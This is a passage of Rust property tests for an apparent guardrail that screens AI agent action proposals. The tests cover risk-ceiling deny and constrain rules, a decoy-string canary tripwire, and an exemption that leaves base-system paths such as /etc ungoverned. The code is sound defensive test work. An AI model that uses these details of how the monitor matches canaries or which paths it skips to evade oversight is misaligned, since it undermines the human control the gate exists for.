            let d = policy_decision(&assess(fused, trust), &policy(ceiling));

            if !fused.is_finite() || !trust.is_finite() {
                assert_eq!(d.verdict, PolicyVerdict::Deny, "non-finite must deny");
                continue;
            }
            if fused > ceiling {
                assert_eq!(
                    d.verdict,
                    PolicyVerdict::Deny,
                    "risk {fused} over ceiling {ceiling} must deny"
                );
            }
            if trust < 100.0 - ceiling {
                assert!(!d.is_allow(), "trust below floor must not allow");
            }
            // The cardinal fail-open check: never ALLOW above the ceiling.
            if d.is_allow() {
                assert!(fused <= ceiling, "ALLOW implies risk within ceiling");
                assert!(trust >= 100.0 - ceiling, "ALLOW implies trust above floor");
            }
        }
    }

    /// INVARIANT (JG-RT-PD1): restriction is monotonic in risk. Any finite risk at
    /// or above the constrain floor (0.40*ceiling) but not over the ceiling must be
    /// CONSTRAINed, never plain-ALLOWed — otherwise the riskiest permitted actions
    /// would get fewer guardrails than mid-band ones. Below the floor: ALLOW.
    #[test]
    fn prop_policy_decision_constrains_up_to_ceiling() {
        let mut rng = Rng(0x00C0_FFEE_1234_5678);
        for _ in 0..100_000 {
            let ceiling = 1.0 + rng.frac(98.0); // (1, 99)
            let fused = rng.frac(ceiling); // finite, within [0, ceiling]
            let trust = 100.0; // above any floor, so trust never forces a deny
            let d = policy_decision(&assess(fused, trust), &policy(ceiling));
            let floor = ceiling * 0.40;
            if fused >= floor {
                assert_eq!(
                    d.verdict,
                    PolicyVerdict::Constrain,
                    "risk {fused} in [{floor}, {ceiling}] must CONSTRAIN, not allow"
                );
            } else {
                assert!(
                    d.is_allow(),
                    "risk {fused} below floor {floor} should allow"
                );
            }
        }
    }

    /// INVARIANT: the canary tripwire fires for a proposal iff some configured,
    /// non-blank decoy is a substring of the proposal's resource surface.
    /// Checked against an independent reference computed here.
    #[test]
    fn prop_canary_trips_iff_decoy_present() {
        let mut rng = Rng(0x0123_4567_89AB_CDEF);
        for _ in 0..100_000 {
            let intent = rng.token(6);
            let path = rng.token(6);
            let proposal = ClientProposal {
                sequence_counter: 1,
                intent_name: Some(intent.clone()),
                action_risk_score: Some(1.0),
                session_privilege_bit: None,
                prompt: None,
                plan: None,
                source_code: None,
                requested_capabilities: vec![],
                proposed_action: Some(ProposedAction::FileWrite {
                    path: path.clone(),
                    contents: String::new(),
                }),
                context_vars: HashMap::new(),
            };
            let n = (rng.next() as usize) % 3;
            let canaries: Vec<String> = (0..n).map(|_| rng.token(3)).collect();

            // Reference: trips iff a non-blank canary is a substring of intent or path.
            let expected = canaries.iter().any(|c| {
                let c = c.trim();
                !c.is_empty() && (intent.contains(c) || path.contains(c))
            });
            let got = proposal_trips_canary(&proposal, &canaries).is_some();
            assert_eq!(
                got, expected,
                "intent={intent:?} path={path:?} canaries={canaries:?}"
            );
        }
    }

    /// ANTI-LOCKOUT INVARIANT: no path under a base-system directory is ever
    /// governed, regardless of the random suffix appended.
    #[test]
    fn prop_base_system_paths_never_governed() {
        const BASES: &[&str] = &[
            "/usr", "/bin", "/sbin", "/lib", "/lib64", "/etc", "/boot", "/sys", "/proc", "/dev",
            "/run",
        ];
        let mut rng = Rng(0xF00D_F00D_1234_5678);
        for _ in 0..50_000 {
            let base = BASES[(rng.next() as usize) % BASES.len()];
            let suffix = rng.token(12);
            let path = if suffix.is_empty() {
                base.to_string()
            } else {
                format!("{base}/{suffix}")
            };
            assert!(is_base_system_path(&path), "{path} should be base-system");
            assert!(
                !path_is_governed(&path),
                "ANTI-LOCKOUT: base-system path {path} must never be governed"
            );
        }
    }
}
